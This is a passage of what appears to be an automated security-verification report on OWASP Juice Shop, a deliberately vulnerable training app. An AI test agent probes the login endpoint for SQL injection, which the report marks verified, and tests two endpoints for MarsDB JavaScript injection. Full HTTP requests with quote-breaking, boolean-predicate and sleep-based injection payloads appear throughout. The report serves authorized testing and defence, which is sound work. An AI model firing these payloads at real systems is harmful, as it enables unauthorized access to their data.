```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦vrf7b7db2a5@example.com⟧'⟦"}⟧

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

Visible text: Error OWASP Juice Shop (Express ^4.22.1) 500 Error at Database.<anonymous> (/juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:185:27) at /juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:183:50 at new Promise (<anonymous>) at Query.run (/juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:183:12) at /juice-shop/node_modules/sequelize/lib/sequeli
[…] excerpt; full record in HAR
```

**Attack · step 7** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦vrf7b7db2a5@example.com\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 9** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦vrf7b7db2a5@example.com`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 11** (syntax break "'") · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
engine error: yes
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦vrf7b7db2a5@example.com⟧'⟦"}⟧

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

Visible text: Error OWASP Juice Shop (Express ^4.22.1) 500 Error at Database.<anonymous> (/juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:185:27) at /juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:183:50 at new Promise (<anonymous>) at Query.run (/juice-shop/node_modules/sequelize/lib/dialects/sqlite/query.js:183:12) at /juice-shop/node_modules/sequelize/lib/sequeli
[…] excerpt; full record in HAR
```

**Attack · step 13** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦vrf7b7db2a5@example.com\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 15** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦vrf7b7db2a5@example.com`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/user/login` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/user/login
Responses  crafted 500 · 401

the agent said: "The email field is concatenated unsanitized into raw SQL; probing for syntax-breaking control characters to confirm injection before further steps."
```

</details>

Cross-run key `routes/login.ts|CWE-89` · files: `evidence/T-011-6b8c42e19bb6cbf5-exchanges.json`, `evidence/T-011-6b8c42e19bb6cbf5-poc.har` · [test details](#details-t-011)

#### ▫ T-011 · SQL injection in login query allows authentication bypass — routes/login.ts:34 · variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-011](../assessment/appsec-assessment-juice-shop-standard.html#t-011) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/login.ts|CWE-89`

### NoSQL injection

<a id="t-033"></a>
#### 🟨 T-033 · Server-side JavaScript injection in MarsDB $where queries · variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-943 · injection | needs-attention | 2026-12-16 06:28 UTC | [F-033](../assessment/appsec-assessment-juice-shop-standard.html#t-033) |

**Why not confirmed:** No proof: the test ran, but the complementary true predicates did not produce the same observation.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/track-order/vrfcf9307c3-baseline` | anonymous | 200, 64 bytes |
| **6** | `GET /rest/track-order/vrfcf9307c3-baseline` | anonymous | 200, 64 bytes |
| **7** | `GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28696354%3D%3D%3D696354%29%20%2…` | anonymous | 200, 78 bytes |
| **8** | `GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28696354%3D%3D%3D702772%29%20%2…` | anonymous | 200, 78 bytes |
| **9** | `GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28702772%21%3D%3D696354%29%20%2…` | anonymous | 200, 78 bytes |
| **10** | `GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28702772%21%3D%3D702772%29%20%2…` | anonymous | 200, 78 bytes |
| 11 | `GET /rest/track-order/vrfcf9307c3-baseline` | anonymous | 200, 64 bytes |
| 12 | `GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28696354%3D%3D%3D696354%29%20%2…` | anonymous | 200, 78 bytes |
| 13 | `GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28696354%3D%3D%3D702772%29%20%2…` | anonymous | 200, 78 bytes |
| 14 | `GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28702772%21%3D%3D696354%29%20%2…` | anonymous | 200, 78 bytes |
| 15 | `GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28702772%21%3D%3D702772%29%20%2…` | anonymous | 200, 78 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-033-c5e7c15916faec0f-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 6** (baseline input) · `GET /rest/track-order/vrfcf9307c3-baseline` as anonymous → 200, 64 bytes

```http
GET /rest/track-order/vrfcf9307c3-baseline HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfcf9307c3-baseline"}]}
```

**Attack · step 7** (true condition) · `GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28696354%3D%3D%3D696354%29%20%2…` as anonymous → 200, 78 bytes

```text
Compared with the false condition in step 8: same status 200; /data/0/orderId has "vrfcf9307c3-baseline696354702772xx" there and "vrfcf9307c3-baseline696354696354xx" here; the proof does not count this difference: the complementary true predicates did not produce the same observation.
```

```http
GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28696354%3D%3D%3D696354%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfcf9307c3-baseline696354696354xx"}]}
```

**Attack · step 8** (false condition) · `GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28696354%3D%3D%3D702772%29%20%2…` as anonymous → 200, 78 bytes

```text
Compared with the normal request in step 6: same status 200; /data/0/orderId has "vrfcf9307c3-baseline" there and "vrfcf9307c3-baseline696354702772xx" here.
```

```http
GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28696354%3D%3D%3D702772%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfcf9307c3-baseline696354702772xx"}]}
```

**Attack · step 9** (true condition, second form) · `GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28702772%21%3D%3D696354%29%20%2…` as anonymous → 200, 78 bytes

```text
Compared with the false condition, second form in step 10: same status 200; /data/0/orderId has "vrfcf9307c3-baseline702772702772xx" there and "vrfcf9307c3-baseline702772696354xx" here; the proof does not count this difference: the complementary true predicates did not produce the same observation.
```

```http
GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28702772%21%3D%3D696354%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfcf9307c3-baseline702772696354xx"}]}
```

**Attack · step 10** (false condition, second form) · `GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28702772%21%3D%3D702772%29%20%2…` as anonymous → 200, 78 bytes

```text
Compared with the normal request in step 6: same status 200; /data/0/orderId has "vrfcf9307c3-baseline" there and "vrfcf9307c3-baseline702772702772xx" here.
```

```http
GET /rest/track-order/vrfcf9307c3-baseline%27%20%26%26%20%28702772%21%3D%3D702772%29%20%26%26%20%27x%27%3D%3D%27x HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"orderId":"vrfcf9307c3-baseline702772702772xx"}]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/track-order/:id` as code.
- **Test** — Recorded 11 HTTP responses, including responses to true and false conditions.
- **Result** — the complementary true predicates did not produce the same observation.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the complementary true predicates did not produce the same observation.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id
Template   vrfcf9307c3-baseline' && {{predicate}} && 'x'=='x
Responses  baseline 200, 64 B; crafted 200, 78 B

the agent said: "id is concatenated unescaped into a MarsDB $where JS predicate (this.orderId === '${id}'), allowing quote-breakout to alter the boolean result independent of actual orderId match."

experiment check: the complementary true predicates did not produce the same observation
verdict not accepted: the true and false controls answer differently, so this is no negative result (experiment of step 5)  (plain: the true and false controls answered differently, so this is not a clean negative result either)
verdict not accepted: the true and false controls answer differently, so this is no negative result (experiment of step 5)  (plain: the true and false controls answered differently, so this is not a clean negative result either)
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-033-c5e7c15916faec0f-poc.har` · [test details](#details-t-033)

#### ⬜ T-033 · Server-side JavaScript injection in MarsDB $where queries · variant variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| ⬜ **Not verified: not reproduced**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | needs-attention | 2026-12-16 06:30 UTC | [F-033](../assessment/appsec-assessment-juice-shop-standard.html#t-033) |

**Why it was flagged:** the assessment's finding at `routes/trackOrder.ts:18, CWE-943`.

**Tested:** `GET /rest/products/1/reviews`, `GET /rest/products/1%20%26%26%20%28546205%3D%3D%3D546205%29/reviews`, `GET /rest/products/1%20%26%26%20%28546205%3D%3D%3D550462%29/reviews`, `GET /rest/products/1%20%26%26%20%28550462%21%3D%3D546205%29/reviews`, `GET /rest/products/1%20%26%26%20%28550462%21%3D%3D550462%29/reviews`, `GET /rest/products/1%27%20%26%26%20%28147097%3D%3D%3D147097%29%20%26%26%20%271%27%3D%3D%2…`, `GET /rest/products/1%27%20%26%26%20%28147097%3D%3D%3D149228%29%20%26%26%20%271%27%3D%3D%2…`, `GET /rest/products/1%27%20%26%26%20%28149228%21%3D%3D147097%29%20%26%26%20%271%27%3D%3D%2…`, `GET /rest/products/1%27%20%26%26%20%28149228%21%3D%3D149228%29%20%26%26%20%271%27%3D%3D%2…`.

**Not tested:** other requests of this finding; no write request was sent. Not verified means these requests did not show the weakness, not that it is absent.

- **Limits:** The true and false controls answered alike in 2 declared contexts (step 10: 1 && {{predicate}}; step 24: 1' && {{predicate}} && '1'=='1); a syntax error the target answers like an empty result is not excluded.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 4 | `GET /rest/products/1%20%7C%7C%20sleep%282000%29%20%7C%7C%201/reviews` | anonymous | 200, 30 bytes |
| 5 | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| 6 | `GET /rest/products/1%20%7C%7C%20sleep%282000%29%20%7C%7C%201/reviews` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **12** | `GET /rest/products/1%20%26%26%20%28546205%3D%3D%3D546205%29/reviews` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/1%20%26%26%20%28546205%3D%3D%3D550462%29/reviews` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/1%20%26%26%20%28550462%21%3D%3D546205%29/reviews` | anonymous | 200, 30 bytes |
| **15** | `GET /rest/products/1%20%26%26%20%28550462%21%3D%3D550462%29/reviews` | anonymous | 200, 30 bytes |
| **16** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **17** | `GET /rest/products/1%20%26%26%20%28546205%3D%3D%3D546205%29/reviews` | anonymous | 200, 30 bytes |
| **18** | `GET /rest/products/1%20%26%26%20%28546205%3D%3D%3D550462%29/reviews` | anonymous | 200, 30 bytes |
| **19** | `GET /rest/products/1%20%26%26%20%28550462%21%3D%3D546205%29/reviews` | anonymous | 200, 30 bytes |
| **20** | `GET /rest/products/1%20%26%26%20%28550462%21%3D%3D550462%29/reviews` | anonymous | 200, 30 bytes |
| **25** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| … | 9 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-033-721fb6069268920f-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 11** (baseline input) · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"cBFTBJ5smaNFZQzEw","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"7iE9TehB4XDBwATBp","liked":true}]}
```

**Normal request · step 16** (baseline input) · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"cBFTBJ5smaNFZQzEw","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"7iE9TehB4XDBwATBp","liked":true}]}
```

**Normal request · step 25** (baseline input) · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"cBFTBJ5smaNFZQzEw","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"7iE9TehB4XDBwATBp","liked":true}]}
```

**Normal request · step 30** (baseline input) · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"cBFTBJ5smaNFZQzEw","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"7iE9TehB4XDBwATBp","liked":true}]}
```

**Attack · step 26** (true condition) · `GET /rest/products/1%27%20%26%26%20%28147097%3D%3D%3D147097%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```text
Compared with the false condition in step 27: same status 200, the same /data (0 entries).
```

```http
GET /rest/products/1%27%20%26%26%20%28147097%3D%3D%3D147097%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 27** (false condition) · `GET /rest/products/1%27%20%26%26%20%28147097%3D%3D%3D149228%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 11: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%27%20%26%26%20%28147097%3D%3D%3D149228%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 28** (true condition, second form) · `GET /rest/products/1%27%20%26%26%20%28149228%21%3D%3D147097%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```text
Compared with the false condition, second form in step 29: same status 200, the same /data (0 entries).
```

```http
GET /rest/products/1%27%20%26%26%20%28149228%21%3D%3D147097%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 29** (false condition, second form) · `GET /rest/products/1%27%20%26%26%20%28149228%21%3D%3D149228%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 11: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%27%20%26%26%20%28149228%21%3D%3D149228%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 31** (true condition) · `GET /rest/products/1%27%20%26%26%20%28147097%3D%3D%3D147097%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```text
Compared with the false condition in step 32: same status 200, the same /data (0 entries).
```

```http
GET /rest/products/1%27%20%26%26%20%28147097%3D%3D%3D147097%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 32** (false condition) · `GET /rest/products/1%27%20%26%26%20%28147097%3D%3D%3D149228%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 11: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%27%20%26%26%20%28147097%3D%3D%3D149228%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 33** (true condition, second form) · `GET /rest/products/1%27%20%26%26%20%28149228%21%3D%3D147097%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```text
Compared with the false condition, second form in step 34: same status 200, the same /data (0 entries).
```

```http
GET /rest/products/1%27%20%26%26%20%28149228%21%3D%3D147097%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 34** (false condition, second form) · `GET /rest/products/1%27%20%26%26%20%28149228%21%3D%3D149228%29%20%26%26%20%271%27%3D%3D%2…` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 11: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%27%20%26%26%20%28149228%21%3D%3D149228%29%20%26%26%20%271%27%3D%3D%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 12** · `GET /rest/products/1%20%26%26%20%28546205%3D%3D%3D546205%29/reviews` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%20%26%26%20%28546205%3D%3D%3D546205%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 13** · `GET /rest/products/1%20%26%26%20%28546205%3D%3D%3D550462%29/reviews` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%20%26%26%20%28546205%3D%3D%3D550462%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 14** · `GET /rest/products/1%20%26%26%20%28550462%21%3D%3D546205%29/reviews` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%20%26%26%20%28550462%21%3D%3D546205%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 15** · `GET /rest/products/1%20%26%26%20%28550462%21%3D%3D550462%29/reviews` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%20%26%26%20%28550462%21%3D%3D550462%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 17** · `GET /rest/products/1%20%26%26%20%28546205%3D%3D%3D546205%29/reviews` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%20%26%26%20%28546205%3D%3D%3D546205%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 18** · `GET /rest/products/1%20%26%26%20%28546205%3D%3D%3D550462%29/reviews` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%20%26%26%20%28546205%3D%3D%3D550462%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 19** · `GET /rest/products/1%20%26%26%20%28550462%21%3D%3D546205%29/reviews` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%20%26%26%20%28550462%21%3D%3D546205%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Step 20** · `GET /rest/products/1%20%26%26%20%28550462%21%3D%3D550462%29/reviews` as anonymous → 200, 30 bytes

```http
GET /rest/products/1%20%26%26%20%28550462%21%3D%3D550462%29/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/:id/reviews` as code.
- **Test** — Recorded 24 HTTP responses, including responses to true and false conditions.
- **Result** — the true predicates produced an empty observation; choose a signal present when the condition holds.
- **Verdict** — 🟢 **Not verified: not reproduced.** Flagged at routes/trackOrder.ts:18, CWE-943.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/:id/reviews
Template   1' && {{predicate}} && '1'=='1
Responses  baseline 200, 395 B; crafted 200, 30 B

the agent said: "If id is concatenated unsanitized into the $where predicate as a quoted string context, a boolean predicate appended after closing the quote should split true/false responses; this tests the second declared context required for a negative verdict."

experiment check: the true predicates produced an empty observation; choose a signal present when the condition holds
verdict not accepted: the experiment of step 2 has no true and false controls; a negative verdict cites boolean experiments
verdict not accepted: the experiment of step 2 has no true and false controls; a negative verdict cites boolean experiments
```

</details>

Cross-run key `routes/trackorder.ts|CWE-943` · files: `evidence/T-033-721fb6069268920f-exchanges.json`, `evidence/T-033-721fb6069268920f-poc.har`

#### 🟨 T-033 · Server-side JavaScript injection in MarsDB $where queries · variant variant-003

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2026-12-16 06:31 UTC | [F-033](../assessment/appsec-assessment-juice-shop-standard.html#t-033) |

**Why not confirmed:** No proof: the test ran, but the true predicates produced an empty observation; choose a signal present when the condition holds.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **6** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **7** | `GET /rest/products/1%27%20%26%26%20%28479769%3D%3D%3D479769%29%20%26%26%20%271/reviews` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/1%27%20%26%26%20%28479769%3D%3D%3D485201%29%20%26%26%20%271/reviews` | anonymous | 200, 30 bytes |
| **9** | `GET /rest/products/1%27%20%26%26%20%28485201%21%3D%3D479769%29%20%26%26%20%271/reviews` | anonymous | 200, 30 bytes |
| **10** | `GET /rest/products/1%27%20%26%26%20%28485201%21%3D%3D485201%29%20%26%26%20%271/reviews` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **12** | `GET /rest/products/1%27%20%26%26%20%28479769%3D%3D%3D479769%29%20%26%26%20%271/reviews` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/1%27%20%26%26%20%28479769%3D%3D%3D485201%29%20%26%26%20%271/reviews` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/1%27%20%26%26%20%28485201%21%3D%3D479769%29%20%26%26%20%271/reviews` | anonymous | 200, 30 bytes |
| **15** | `GET /rest/products/1%27%20%26%26%20%28485201%21%3D%3D485201%29%20%26%26%20%271/reviews` | anonymous | 200, 30 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-033-9b5f0f072f2c342b-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 6** (baseline input) · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"cBFTBJ5smaNFZQzEw","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"7iE9TehB4XDBwATBp","liked":true}]}
```

**Normal request · step 11** (baseline input) · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[{"message":"One of my favorites!","author":"admin@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"cBFTBJ5smaNFZQzEw","liked":true},{"message":"Great! We'll have an apple party. Everyone brings an apple and - STUFFS IT DOWN EACH OTHER'S THROAT!","author":"basil@juice-sh.op","product":1,"likesCount":0,"likedBy":[],"_id":"7iE9TehB4XDBwATBp","liked":true}]}
```

**Attack · step 7** (true condition) · `GET /rest/products/1%27%20%26%26%20%28479769%3D%3D%3D479769%29%20%26%26%20%271/reviews` as anonymous → 200, 30 bytes

```text
Compared with the false condition in step 8: same status 200, the same /data (0 entries).
```

```http
GET /rest/products/1%27%20%26%26%20%28479769%3D%3D%3D479769%29%20%26%26%20%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 8** (false condition) · `GET /rest/products/1%27%20%26%26%20%28479769%3D%3D%3D485201%29%20%26%26%20%271/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 6: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%27%20%26%26%20%28479769%3D%3D%3D485201%29%20%26%26%20%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 9** (true condition, second form) · `GET /rest/products/1%27%20%26%26%20%28485201%21%3D%3D479769%29%20%26%26%20%271/reviews` as anonymous → 200, 30 bytes

```text
Compared with the false condition, second form in step 10: same status 200, the same /data (0 entries).
```

```http
GET /rest/products/1%27%20%26%26%20%28485201%21%3D%3D479769%29%20%26%26%20%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 10** (false condition, second form) · `GET /rest/products/1%27%20%26%26%20%28485201%21%3D%3D485201%29%20%26%26%20%271/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 6: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%27%20%26%26%20%28485201%21%3D%3D485201%29%20%26%26%20%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 12** (true condition) · `GET /rest/products/1%27%20%26%26%20%28479769%3D%3D%3D479769%29%20%26%26%20%271/reviews` as anonymous → 200, 30 bytes

```text
Compared with the false condition in step 13: same status 200, the same /data (0 entries).
```

```http
GET /rest/products/1%27%20%26%26%20%28479769%3D%3D%3D479769%29%20%26%26%20%271/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 13** (false condition) · `GET /rest/products/1%27%20%26%26%20%28479769%3D%3D%3D485201%29%20%26%26%20%271/reviews` as anonymous → 200, 30 bytes

```text
Compared with the normal request in step 6: same status 200; /data has 2 entries there and 0 entries here.
```

```http
GET /rest/products/1%27%20%26%26%20%28479769%3D%3D%3D485201%29%20%26%26%20%271/reviews HTTP/1.1

